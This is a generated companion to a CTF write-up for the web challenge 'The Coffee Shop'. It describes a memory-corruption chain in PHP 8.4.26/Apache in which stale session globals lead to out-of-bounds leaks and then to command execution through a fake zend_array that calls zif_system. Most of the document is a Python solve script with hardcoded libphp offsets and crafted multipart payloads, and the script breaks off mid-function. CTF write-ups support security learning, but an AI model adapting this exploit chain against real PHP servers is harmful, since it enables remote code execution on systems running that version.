# The Coffee Shop

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B5181F9AE8F4B4D0`
> Repository: ushoxa/HI-Cyber-Con-2026-CTF
> Original path: Web/The Coffee Shop/The Coffee Shop.md
> Source: https://github.com/ushoxa/HI-Cyber-Con-2026-CTF/blob/5a244e972dd80965ae1d786de3661c334351a04e/Web/The%20Coffee%20Shop/The%20Coffee%20Shop.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `file_upload`
**Platform:** HI Cyber Con 2026 CTF
**Difficulty:** 

## Description

The storefront is a decoy: the vulnerability is the pinned PHP 8.4.26 / Apache runtime. Using the php2shell OOM / stale-session-globals chain, a dangling PS(id) is turned into an out-of-bounds read through Set-Cookie, and a dangling PS(hash_serialize_verifier) is turned into a fake zend_array whose pDestructor is zif_system, giving command execution. The instancer proxy only forwards a few KB of upstream response headers (4.4 KB was observed to pass; the published 800 KB leak cannot be delivered), so the exploit splits the leak into two 4 KB windows (libphp base and Zend MM main-chunk base), then runs A2/B2 and reads the after-hours ledger.

## Concept

The storefront is a decoy: the vulnerability is the pinned PHP 8.4.26 / Apache runtime. Using the php2shell OOM / stale-session-globals chain, a dangling PS(id) is turned into an out-of-bounds read through Set-Cookie, and a dangling PS(hash_serialize_verifier) is turned into a fake zend_array whose pDestructor is zif_system, giving command execution. The instancer proxy only forwards a few KB of upstream response headers (4.4 KB was observed to pass; the published 800 KB leak cannot be delivered), so the exploit splits the leak into two 4 KB windows (libphp base and Zend MM main-chunk base), then runs A2/B2 and reads the after-hours ledger.

## Objective

Reproduce the documented solution for The Coffee Shop and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Step 3: Read the ledger
- Solve script

## Tools

python, strings, file

## Phases

### analysis: Step 3: Read the ledger

/usr/local/bin/coffee-entrypoint writes the platform-provided $RCTF_FLAG into /tmp/ember-oak-private/after-hours-ledger.txt (mode 0400, owned by www-data) at container start. The RCE command copies that file to the webroot, and the flag is returned over HTTP: The _c22ce82f54 suffix is the per-team component; submitting the base flag without it is rejected (badFlag), while the full ledger value is accepted (goodFlag). The phrase local_development_only_do_not_submit is part of the flag text and is

Documented artifact:
EMBER & OAK | INTERNAL SHIFT LEDGER
Private: the after-hours roast blend is not for guests.
Master batch authorization: <REDACTED_FLAG>
Signed: head roaster

**Expected:** returned over HTTP: The _c22ce82f54 suffix is the per-team component; submitting the base flag without it is rejected (badFlag), while the full ledger value is accepted (goodFlag).

### exploitation: Solve script

Save as solve.py, set HOST to the current instance, and run it. It needs only the Python standard library. The script leaks both addresses, runs A2/B2, then copies the ledger to the webroot and prints the flag.

```python
#!/usr/bin/env python3
# The Coffee Shop - Hidden Investigations CTF
# php2shell chain: OOM -> stale session globals -> two small OOB leaks -> RCE.
import socket, ssl, struct, time, re, urllib.parse

HOST = "the-coffee-shop-XXXXXXXX.chall.hiddeninvestigations.net"
PORT = 443

BOUNDARY = b"C" * 10
Q = "?q0000000=v&q0000001=v&q0000002=v&q0000003=v&q0000004=v"
PAGE = 0x137

# php:8.4.26-apache (Debian bookworm)
ZDTOR_OFF = 0x65EB60   # zval_ptr_dtor
ZIF_OFF = 0x465370     # zif_system
S_OFF = 0xF8398        # fake zend_array in the Zend MM main chunk
DELTA_MIN, DELTA_MAX = 0x1A00000, 0x1F00000

CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE  # CTF endpoint uses a wildcard certificate

class Conn:
    def __init__(self):
        raw = socket.create_connection((HOST, PORT), timeout=30)
        self.s = CTX.wrap_socket(raw, server_hostname=HOST)
        self.s.settimeout(180)
        self.buf = b""

    def close(self):
        try:
            self.s.close()
        except OSError:
            pass

    def _more(self):
        chunk = self.s.recv(65536)
        if not chunk:
            raise EOFError
        self.buf += chunk

    def resp(self):
        while b"\r\n\r\n" not in self.buf:
            self._more()
        head, _, self.buf = self.buf.partition(b"\r\n\r\n")
        lines = head.split(b"\r\n")
        status = lines[0]
        hdrs = {}
        for line in lines[1:]:
            key, _, val = line.partition(b":")
            hdrs[key.strip().lower()] = val.strip()
        body = b""
        if b"chunked" in hdrs.get(b"transfer-encoding", b"").lower():
            while True:
                while b"\r\n" not in self.buf:
                    self._more()
                line, _, self.buf = self.buf.partition(b"\r\n")
                size = int(line.split(b";")[0], 16)
                while len(self.buf) < size + 2:
                    self._more()
                body += self.buf[:size]
                self.buf = self.buf[size + 2:]
                if size == 0:
                    break
        elif b"content-length" in hdrs:
            size = int(hdrs[b"content-length"])
            while len(self.buf) < size:
                self._more()
            body, self.buf = self.buf[:size], self.buf[size:]
        else:
            try:
                while True:
                    self._more()
            except EOFError:
                pass
            body, self.buf = self.buf, b""
        return status, hdrs, body

    def send_chunked(self, path, body):
        head = (f"POST {path} HTTP/1.1\r\nHost: {HOST}\r\n"
                f"Content-Type: multipart/form-data; boundary={BOUNDARY.decode()}\r\n"
                f"Transfer-Encoding: chunked\r\n\r\n").encode()
        out = bytearray(head)
        for i in range(0, len(body), 65536):
            piece = body[i:i + 65536]
            out += ("%x\r\n" % len(piece)).encode() + piece + b"\r\n"
        out += b"0\r\n\r\n"
        self.s.sendall(out)

    def send_plain(self, path, body):
        head = (f"POST {path} HTTP/1.1\r\nHost: {HOST}\r\n"
                f"Content-Type: multipart/form-data; boundary={BOUNDARY.decode()}\r\n"
                f"Content-Length: {len(body)}\r\n\r\n").encode()
        self.s.sendall(head + body)

    def get(self, path):
        req = (f"GET {path} HTTP/1.1\r\nHost: {HOST}\r\n"
               f"Connection: close\r\n\r\n").encode()
        self.s.sendall(req)
        return self.resp()

def part(name, value=b"", filename=None, ctype=None):
    out = bytearray(b"--" + BOUNDARY +
                    b"\r\nContent-Disposition: form-data; name=\"" + name + b"\"")
    if filename is not None:
        out += b"; filename=\"" + filename + b"\""
    out += b"\r\n"
    if ctype is not None:
        out += b"Content-Type: " + ctype + b"\r\n"
    out += b"\r\n" + value + b"\r\n"
    return bytes(out)

def a1_body(parts=860, depth=64, key_pad=90, fillers=14, big=78, big_len=8000,
            burners=20, burner_len=4000, progress_len=4000, sid_hex="00"):
    out = bytearray()
    out += part(b"PHPSESSID", bytes.fromhex(sid_hex))
    for i in range(parts):
        name = (("files[R%05d%s]" % (i, "K" * key_pad)).encode() +
                b"[a]" * (depth - 2))
        ctype = b"C" * 103 if i == 0 else (b"C" * 231 if i == 1
                                           else b"application/octet-stream")
        out += b"--" + BOUNDARY + b"\r\nContent-Disposition: form-data; name=\""
        out += name + b"\""
        out += b"; filename=\"" + (b"A" if i < 2 else b"") + b"\""
        out += b"\r\nContent-Type: " + ctype + b"\r\n\r\n"
    for i in range(fillers):
        out += part(("f%04d" % i).encode().ljust(103, b"x")[:103], b"v" * 8)
    for i in range(big):
        out += part(("b%04d" % i).encode(), b"B" * big_len)
    for i in range(burners):
        out += part(("u%02d" % i).encode(), b"U" * burner_len)
    out += part(b"PHP_SESSION_UPLOAD_PROGRESS", b"k" * progress_len)
    o
```

## Source

- Repository: `ushoxa/HI-Cyber-Con-2026-CTF`
- Path: `Web/The Coffee Shop/The Coffee Shop.md`
- Commit: `5a244e972dd80965ae1d786de3661c334351a04e`
- URL: https://github.com/ushoxa/HI-Cyber-Con-2026-CTF/blob/5a244e972dd80965ae1d786de3661c334351a04e/Web/The%20Coffee%20Shop/The%20Coffee%20Shop.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
